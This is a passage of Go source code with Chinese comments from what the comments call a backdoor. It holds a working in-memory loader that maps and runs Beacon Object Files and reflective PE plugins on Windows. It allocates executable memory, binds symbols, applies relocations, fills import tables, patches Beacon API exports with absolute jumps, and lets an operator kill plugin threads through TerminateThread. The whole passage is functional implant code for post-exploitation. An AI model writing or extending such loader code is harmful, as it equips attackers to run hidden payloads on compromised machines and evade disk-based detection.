	defer activeHost.Store(nil)
	syms, err := bof.BindSymbols(f, layout, newResolver(h), mem)
	if err != nil {
		freeMemory(base)
		return "", fmt.Errorf("符号绑定失败：%w", err)
	}
	if err := bof.ApplyRelocations(f, layout, syms, mem); err != nil {
		freeMemory(base)
		return "", fmt.Errorf("重定位失败：%w", err)
	}
	entryAddr := syms[entrySym.Index]
	if entryAddr == 0 {
		freeMemory(base)
		return "", fmt.Errorf("入口地址为空")
	}

	argsAddr := base + layout.ImageSize
	if len(args) > 0 {
		mem.Write(argsAddr, args)
	}
	out, stillRunning, err := runNative(entryAddr, argsAddr, uintptr(len(args)), h, base, total)
	if err != nil {
		return "", err
	}
	if stillRunning {
		// 超时路径：内存由运行中的插件继续使用，这里不能释放。
		return out, nil
	}
	return out, nil
}

// runBOFPluginRegistered 是 runBOFPlugin 的 0xAB 治理版本。
//
// 与原版的差别只有两处，都是为了可观测 / 可控制：
//   - 输出缓冲接到登记表上（list 能报已收集字节数；kill 终止后能回带输出）；
//   - 插件入口线程的句柄登记为终止动作（操作员经 0xAB kill 时发
//     TerminateThread）。
//
// 阶段语义：入口执行中为 `entry`；入口已返回但回调未注销（BOF 自建线程）时
// 阶段转为 `async`，此时**没有**可终止的句柄，kill 会如实回「无法被终止」
// 而不是谎称已终止（规范 §3.5 明确要求）。
func runBOFPluginRegistered(entry *pluginEntry, entryName string, args, obj []byte) (string, error) {
	if err := bof.CheckHeader(obj); err != nil {
		return "", fmt.Errorf("COFF 校验失败：%w", err)
	}
	f, err := bof.Parse(obj)
	if err != nil {
		return "", fmt.Errorf("COFF 解析失败：%w", err)
	}
	entrySym, err := f.FindEntry(entryName)
	if err != nil {
		return "", fmt.Errorf("找不到 BOF 入口 %q：%w", entryName, err)
	}
	layout, err := bof.PlanLayout(f)
	if err != nil {
		return "", fmt.Errorf("规划映像布局失败：%w", err)
	}
	total := layout.ImageSize + uintptr(len(args)) + 64
	base, err := virtualAlloc(total)
	if err != nil {
		return "", err
	}
	layout.PlanWithBase(base)
	mem := winMemory{base: base, size: total}
	if err := bof.CopySections(layout, mem); err != nil {
		freeMemory(base)
		return "", fmt.Errorf("拷贝节失败：%w", err)
	}

	h := newBeaconHost()
	// 输出缓冲接到登记表：插件的输出同时进宿主缓冲与登记表缓冲。
	registry := entry.registry
	registry.SetOutput(entry, bofOutputAdapter{out: h.out})
	defer registry.SetOutput(entry, nil)

	syms, err := bof.BindSymbols(f, layout, newResolver(h), mem)
	if err != nil {
		freeMemory(base)
		return "", fmt.Errorf("符号绑定失败：%w", err)
	}
	if err := bof.ApplyRelocations(f, layout, syms, mem); err != nil {
		freeMemory(base)
		return "", fmt.Errorf("重定位失败：%w", err)
	}
	entryAddr := syms[entrySym.Index]
	if entryAddr == 0 {
		freeMemory(base)
		return "", fmt.Errorf("入口地址为空")
	}
	argsAddr := base + layout.ImageSize
	if len(args) > 0 {
		mem.Write(argsAddr, args)
	}
	out, stillRunning, err := runNativeKillable(entry, entryAddr, argsAddr, uintptr(len(args)), h, base, total)
	if err != nil {
		return "", err
	}
	if stillRunning {
		return out, nil
	}
	return out, nil
}

// runNativeKillable 是 runNative 的可终止版本：登记线程句柄以便 0xAB kill。
//
// 线程句柄的取得有一个坑：Go 的 goroutine 不保证固定绑定在一个 OS 线程上，
// 但 SyscallN 会把当前线程切到系统调用所在的线程。为了拿到**真正执行插件
// 代码的那个线程**的句柄，取句柄的调用必须与插件调用在同一 goroutine 里、
// 且紧邻执行。因此这里在插件 goroutine 内先取句柄再调入口。
//
// 另一个坑：TerminateThread 杀的是 **OS 线程**，插件 goroutine 的 defer
// （含「释放会话位」与「回收镜像」）**不会执行**。因此会话位的释放必须由
// kill 侧主动完成——否则被 kill 的插件会永久占住单会话位，之后所有 BOF/PE
// 任务都被拒（规范 §3.5 要求「kill 释放会话位后 MUST 接受新任务」）。
// 镜像是**不回收**的：被终止的线程可能还在碰那块内存（规范对 Windows 入口
// 阶段的已知限制：「失败回落放弃等待，镜像不回收」）。
func runNativeKillable(entry *pluginEntry, entryAddr, argsPtr, argsLen uintptr, h *beaconHost, base uintptr, total uintptr) (string, bool, error) {
	if !pluginSlot.CompareAndSwap(false, true) {
		freeMemory(base)
		return "", false, fmt.Errorf("另一个 bof/pe 插件仍在执行（单会话位），本次任务未执行")
	}
	activeHost.Store(h)
	done := make(chan struct{})
	var panicText string
	var thread uintptr
	// terminated 标记「已被操作员强制终止」，用于在结果里如实回带。
	var terminated atomic.Bool
	// slotReleased 保证会话位只被释放一次（kill 与正常结束两条路径竞争）。
	var slotReleased sync.Once
	releaseSlot := func() { slotReleased.Do(func() { pluginSlot.Store(false) }) }
	go func() {
		defer func() {
			if p := recover(); p != nil {
				panicText = fmt.Sprintf("%v", p)
			}
			close(done)
		}()
		// 在执行插件的同一个 goroutine 里取当前线程的**真实句柄**。
		//
		// GetCurrentThread 给的是伪句柄（只在调用线程内有效），必须
		// DuplicateHandle 成真实句柄才能跨线程使用——否则 kill 处理器的
		// TerminateThread 会作用到自己身上，处理器当场死掉，操作员永远
		// 收不到 kill 的回执。
		thread = duplicateCurrentThread()
		if thread != 0 {
			entry.registry.SetKill(entry, func() bool {
				if terminated.Load() {
					return true
				}
				// TerminateThread 的成功返回不代表线程已退出，但足以让它
				// 不再执行后续指令。规范允许「尽力 TerminateThread」。
				rc := call2(procTerminateThread, thread, 1)
				if rc == 0 {
					return false
				}
				terminated.Store(true)
				// 被终止的线程不会执行 defer，会话位必须在这里释放。
				// 镜像不回收（被终止线程可能仍在访问它）。
				releaseSlot()
				return true
			})
		}
		_, _, _ = syscall.SyscallN(entryAddr, argsPtr, argsLen)
	}()
	select {
	case <-done:
		activeHost.Store(nil)
		releaseSlot()
		out := h.out.String()
		if terminated.Load() {
			// 被 kill 的路径：镜像已由 kill 侧放弃回收，这里也不再释放
			// （重复 VirtualFree 会让仍在运行的线程踩到已释放的内存）。
			return out + fmt.Sprintf("\n[已被操作员强制终止（插件编号 #%d）]", entry.ID), false, nil
		}
		freeMemory(base)
		if panicText != "" {
			return out, false, fmt.Errorf("插件执行触发异常（多为 CRT/TLS 未初始化的访问违例）：%s",
				firstLine(panicText))
		}
		return out, false, nil
	case <-time.After(pluginRunTimeout):
		// 镜像与会话位都保留：插件可能仍在写内存、仍会回调宿主。
		//
		// 阶段转为 async：入口已返回（超时到达意味着入口 goroutine 已退出或
		// 卡住），但插件自建的线程可能还在跑。此时没有可终止句柄。
		entry.registry.SetPhase(entry, phaseAsync)
		entry.registry.SetKill(entry, nil)
		out := h.out.String()
		return out + fmt.Sprintf("\n[插件超时：已等待 %s，插件仍在运行；本次先回报已收集的输出]", pluginRunTimeout), true, nil
	}
}

// duplicateCurrentThread 返回当前线程的**真实**句柄（可跨线程使用）。
//
// GetCurrentThread 返回伪句柄（值固定为 -2），只在调用它的那个线程内有意义。
// 从别的线程拿它去 TerminateThread，Windows 会当成「当前线程」——也就是调用
// 者的线程自己：kill 处理器会在回报结果前把自己杀掉，操作员永远看不到回执。
//
// DuplicateHandle 把伪句柄复制成真实句柄，这样别的线程才能正确地终止它。
// 失败返回 0（此时 kill 语义降级为「无法终止」，如实回报而不是假装成功）。
func duplicateCurrentThread() uintptr {
	pseudo := call1(procGetCurrentThread, 0)
	if pseudo == 0 {
		return 0
	}
	process := call1(procGetCurrentProcess, 0)
	if process == 0 {
		return 0
	}
	var real uintptr
	// DuplicateHandle(srcProcess, pseudo, dstProcess, &out, 0, FALSE, DUPLICATE_SAME_ACCESS)
	ok := call7(procDuplicateHandle, process, pseudo, process, uintptr(unsafe.Pointer(&real)),
		0, 0, 0x2 /* DUPLICATE_SAME_ACCESS */)
	if ok == 0 {
		return 0
	}
	return real
}

// freeMemory 释放 VirtualAlloc 分配的内存。
func freeMemory(addr uintptr) {
	if addr == 0 {
		return
	}
	_ = call3(procVirtualFree, addr, 0, 0x8000 /* MEM_RELEASE */)
}

// mappedPE 是已经映射并修复完毕、可以直接调用入口的 bof-pe 映像。
type mappedPE struct {
	// entryAddr 是入口导出在本进程内存里的绝对地址。
	entryAddr uintptr
	// argsAddr 是参数区地址（映像末尾之后）。
	argsAddr uintptr
	// base / total 是 VirtualAlloc 分配出来的映像区；由 runNative /
	// runNativeKillable 在插件结束后回收（超时/被 kill 时保留，避免仍在运行的
	// 线程踩到已释放的内存）。
	base  uintptr
	total uintptr
}

// mapPEPlugin 校验并映射 bof-pe 映像：拷贝头与节、填充导入表、做基址重定位、
// 覆写 Beacon API 导出占位。
//
// 调用方负责把返回的 base 交给 runNative / runNativeKillable 回收；失败路径在
// 本函数内释放内存。这里不设置 activeHost：映射阶段不会回调宿主（插件入口尚未
// 执行），由调用方在进入 runNative* 时设置/清理。
func mapPEPlugin(img []byte, entryName string, args []byte, h *beaconHost) (mappedPE, error) {
	if err := bof.CheckPEHeader(img, entryName); err != nil {
		return mappedPE{}, fmt.Errorf("PE 校验失败：%w", err)
	}
	f, err := bof.ParsePE(img)
	if err != nil {
		return mappedPE{}, fmt.Errorf("PE 解析失败：%w", err)
	}
	entryRVA, ok := f.ExportFuncs[entryName]
	if !ok {
		return mappedPE{}, fmt.Errorf("PE 导出表不含入口 %q", entryName)
	}
	// EXE 形态的映像通常依赖 CRT/TLS 启动（__getmainargs / _initterm / TLS 回调）。
	// 本后门不做 CRT 初始化，直接调导出会让插件在未初始化的全局上崩溃——那样的
	// 崩溃在进程内无法恢复，会带走整个后门。所以这里先做一次预检：只有「不依赖
	// CRT 启动符号的 EXE」与 DLL 形态才允许继续。
	if err := checkCRTDependency(f); err != nil {
		return mappedPE{}, err
	}
	total := uintptr(f.SizeOfImage) + uintptr(len(args)) + 64
	base, err := virtualAlloc(total)
	if err != nil {
		return mappedPE{}, err
	}
	// 失败路径统一释放映像；成功返回后由 runNative / runNativeKillable 接管回收。
	fail := func(err error) (mappedPE, error) {
		freeMemory(base)
		return mappedPE{}, err
	}
	mem := winMemory{base: base, size: total}

	// 1) 拷贝 PE 头与各节到映像。
	if n := headersLength(f, img); n > 0 {
		if n > len(img) {
			n = len(img)
		}
		mem.Write(base, img[:n])
	}
	for _, s := range f.Sections {
		raw := f.SectionRaw(s)
		if len(raw) == 0 {
			continue
		}
		if uint64(len(raw)) > uint64(s.VirtualSize) {
			raw = raw[:s.VirtualSize]
		}
		mem.Write(base+uintptr(s.VirtualAddress), raw)
	}

	r := newResolver(h)

	// 2) 填充导入表：Beacon API 直接指向宿主回调（等价于「导出占位覆写」），
	//    其余按 DLL 走 LoadLibrary/GetProcAddress。
	imports, err := f.Imports()
	if err != nil {
		return fail(fmt.Errorf("解析导入表失败：%w", err))
	}
	for _, imp := range imports {
		for _, fn := range imp.Functions {
			var addr uintptr
			switch {
			case fn.IsOrdinal:
				addr, err = r.procOrdinal(imp.DLL, fn.Ordinal)
			case isBeaconCompatDLL(imp.DLL):
				// bof-pe 的 Beacon API 走「兼容 DLL」影子导入：由宿主直接填 IAT，
				// 不需要磁盘上真的存在 beacon_compatibility.dll。
				a, ok := h.apiAddr(fn.Name)
				if !ok {
					err = fmt.Errorf("宿主未实现该 Beacon API")
				}
				addr = a
			default:
				addr, err = r.proc(imp.DLL, fn.Name)
			}
			if err != nil {
				return fail(fmt.Errorf("导入 %s!%s 失败：%w", imp.DLL, fn.Name, err))
			}
			var slot [8]byte
			binary.LittleEndian.PutUint64(slot[:], uint64(addr))
			mem.Write(base+uintptr(fn.IATRVA), slot[:])
		}
	}

	// 3) 基址重定位：只处理 x64 的 DIR64（类型 10）。
	blocks, err := f.RelocBlocks()
	if err != nil {
		return fail(fmt.Errorf("解析重定位表失败：%w", err))
	}
	delta := int64(base) - int64(f.ImageBase)
	if delta != 0 {
		for _, blk := range blocks {
			for _, ent := range blk.Entries {
				if ent.Type != bof.PERelocHigh64 {
					continue
				}
				at := base + uintptr(blk.PageRVA) + uintptr(ent.Offset)
				cur := *(*uint64)(asPointer(at))
				*(*uint64)(asPointer(at)) = uint64(int64(cur) + delta)
			}
		}
	}

	// 4) 导出占位覆写：插件常把自己用到的 Beacon API 作为导出符号一起带进来
	//    （静态占位函数），loader 负责把这几个函数体改写成「跳到宿主实现」。
	//    这就是 spec 里说的「导出占位覆写」路径；不覆写时插件会调用到自己的空壳，
	//    表现为「执行成功但没有任何输出」。
	if patched := patchBeaconExports(f, base, h); patched > 0 {
		// 覆写成功与否不影响后续调用，只在失败时由插件行为体现。
		_ = patched
	}

	argsAddr := base + uintptr(f.SizeOfImage)
	if len(args) > 0 {
		mem.Write(argsAddr, args)
	}
	return mappedPE{
		entryAddr: base + uintptr(entryRVA),
		argsAddr:  argsAddr,
		base:      base,
		total:     total,
	}, nil
}

// runPEPlugin 在进程内映射并调用 bof-pe 导出的入口。
//
// 该路径用于 PE 插件子进程隔离（-run-plugin=pe）：调用发生在一次性的子进程里，
// 不需要 0xAB 登记/终止治理；反射/注入实例回退进程内执行时走
// runPEPluginRegistered。
func runPEPlugin(img []byte, entry string, args []byte) (string, error) {
	h := newBeaconHost()
	// activeHost 覆盖映射+执行窗口：正常映射期不会回调宿主，但保持与原实现一致；
	// runNative 执行结束（或超时返回）后清空。
	activeHost.Store(h)
	defer activeHost.Store(nil)

	m, err := mapPEPlugin(img, entry, args, h)
	if err != nil {
		return "", err
	}
	out, _, err := runNative(m.entryAddr, m.argsAddr, uintptr(len(args)), h, m.base, m.total)
	if err != nil {
		return "", err
	}
	return out, nil
}

// runPEPluginRegistered 是 runPEPlugin 的 0xAB 治理版本（反射/注入实例回退用）。
//
// 与 runBOFPluginRegistered 对齐：
//   - 输出缓冲接到登记表（list 报已收集字节数；kill 后可回带终止前输出）；
//   - 入口执行阶段登记线程句柄为终止动作（0xAB kill 走 TerminateThread，并由
//     kill 侧释放单会话位）；
//   - 与 BOF 共用 pluginSlot 单会话位；超时后阶段转 async 并保留镜像/会话位，
//     kill 会如实回报「无法终止」（与 BOF 超时语义一致）。
//
// 已知限制（进程内执行的固有代价，操作员需知悉）：
//   - 插件原生崩溃若未被 Go 运行时转成可 recover 的 panic（例如坏栈/挂死/异常
//     路径），可能带走宿主进程；独立 exe 因此仍优先走子进程隔离；
//   - TerminateThread 是尽力而为：被杀线程持有的锁不会释放，若插件正持有堆锁/
//     加载器锁，宿主之后可能死锁（与 BOF kill 同一限制）；
//   - 超时后没有可终止的入口线程句柄（插件可能自建线程仍在跑），kill 报告
//     「无法终止」而不是谎称已终止。
func runPEPluginRegistered(entry *pluginEntry, entryName string, args, img []byte) (string, error) {
	h := newBeaconHost()
	registry := entry.registry
	registry.SetOutput(entry, bofOutputAdapter{out: h.out})
	defer registry.SetOutput(entry, nil)

	m, err := mapPEPlugin(img, entryName, args, h)
	if err != nil {
		return "", err
	}
	out, stillRunning, err := runNativeKillable(entry, m.entryAddr, m.argsAddr, uintptr(len(args)), h, m.base, m.total)
	if err != nil {
		return "", err
	}
	if stillRunning {
		return out, nil
	}
	return out, nil
}

// crtStartupImports 是 CRT/TLS 启动链上的符号：出现它们就说明该映像需要
// 真正的进程启动流程，而不能「只调导出」。
var crtStartupImports = map[string]bool{
	"__getmainargs": true, "__set_app_type": true, "__setusermatherr": true,
	"_initterm": true, "_initterm_e": true, "_amsg_exit": true, "_cexit": true,
	"_c_exit": true, "__cxa_atexit": true, "__main": true, "_pei386_runtime_relocator": true,
	"__mingw_TLScallback": true, "_CRT_INIT": true, "_DoResume": true,
}

// checkCRTDependency 拒绝那些必须经过 CRT/TLS 启动才能安全执行的映像。
//
// 依据：EXE 形态的 bof-pe 在被 loader 直接调用导出时，stdio 全局、异常表与 TLS
// 都还没初始化；一旦插件用到它们就是访问违例，而进程内的访问违例无法恢复。
// DLL 形态的 bof-pe 是平台约定的主要形态（构建器默认产出 DLL/COFF），因此只对
// EXE 形态做这道预检。
func checkCRTDependency(f *bof.PEFile) error {
	const imageFileDLL = 0x2000
	if f.Characteristics&imageFileDLL != 0 {
		return nil // DLL 形态：不经过 CRT 启动流程，直接调导出是安全的。
	}
	imports, err := f.Imports()
	if err != nil {
		return fmt.Errorf("解析导入表失败：%w", err)
	}
	for _, imp := range imports {
		for _, fn := range imp.Functions {
			if crtStartupImports[fn.Name] {
				return fmt.Errorf("EXE 形态的 bof-pe 依赖 CRT/TLS 启动（导入 %s）："+
					"本后门只调用导出、不跑进程启动流程，因此该形态无法执行；请改用 DLL 形态", fn.Name)
			}
		}
	}
	return nil
}

// patchBeaconExports 把插件自带的 Beacon API 占位导出改写成绝对跳转。
//
// 改写序列（x64）：`mov rax, imm64; jmp rax`（12 字节）——用绝对跳转而不是
// rel32，是因为宿主回调地址与映像基址可能相距超过 2GB。
func patchBeaconExports(f *bof.PEFile, base uintptr, h *beaconHost) int {
	patched := 0
	for name, rva := range f.ExportFuncs {
		target, ok := h.apiAddr(name)
		if !ok || target == 0 {
			continue
		}
		at := base + uintptr(rva)
		code := make([]byte, 12)
		code[0], code[1] = 0x48, 0xB8 // mov rax, imm64
		binary.LittleEndian.PutUint64(code[2:10], uint64(target))
		code[10], code[11] = 0xFF, 0xE0 // jmp rax
		copy(unsafe.Slice((*byte)(asPointer(at)), len(code)), code)
		patched++
	}
	return patched
}

// headersLength 返回 PE 头区长度（首个节原始数据的起始偏移，回落 0x400）。
func headersLength(f *bof.PEFile, img []byte) int {
	best := 0
	for _, s := range f.Sections {
		if s.PointerToRaw == 0 {
			continue
		}
		if best == 0 || int(s.PointerToRaw) < best {
			best = int(s.PointerToRaw)
		}
	}
	if best == 0 {
		best = 0x400
	}
	if best > len(img) {
		best = len(img)
	}
	return best
}

// isBeaconCompatDLL 判断导入的 DLL 是否是 Beacon API 的兼容影子 DLL。
func isBeaconCompatDLL(name string) bool {
	return indexByte(upper(name), 'B') >= 0 && containsFold(name, "beacon")
}

// containsFold 判断 s 是否包含子串 sub（ASCII 大小写不敏感）。
func containsFold(s, sub string) bool {
	if sub == "" {
		return true
	}
	ls, lsub := lower(s), lower(sub)
	for i := 0; i+len(lsub) <= len(ls); i++ {
		if ls[i:i+len(lsub)] == lsub {
			return true
		}
	}
	return false
}

// lower 把 ASCII 字母转小写。
func lower(s string) string {
	out := []byte(s)
	for i, b := range out {
		if b >= 'A' && b <= 'Z' {
			out[i] = b + 'a' - 'A'
		}
	}
	return string(out)
}

// procOrdinal 解析按序数导入。
func (r *bofResolver) procOrdinal(dllName string, ordinal uint32) (uintptr, error) {
	key := fmt.Sprintf("%s!#%d", dllName, ordinal)
	if addr, ok := r.fn[key]; ok {
		return addr, nil
	}
	module, ok := r.dll[dllName]
	if !ok {
		namePtr, err := syscall.BytePtrFromString(dllName)
		if err != nil {
			return 0, err
		}
		addr := call1(procLoadLibraryA, uintptr(unsafe.Pointer(namePtr)))
		if addr == 0 {
			return 0, fmt.Errorf("加载 %s 失败", dllName)
		}
		r.dll[dllName] = addr
		module = addr
	}
	addr := call2(procGetProcAddr, module, uintptr(ordinal))
	if addr == 0 {
		return 0, fmt.Errorf("%s 不含序数 %d", dllName, ordinal)
	}
	r.fn[key] = addr
	return addr, nil
}
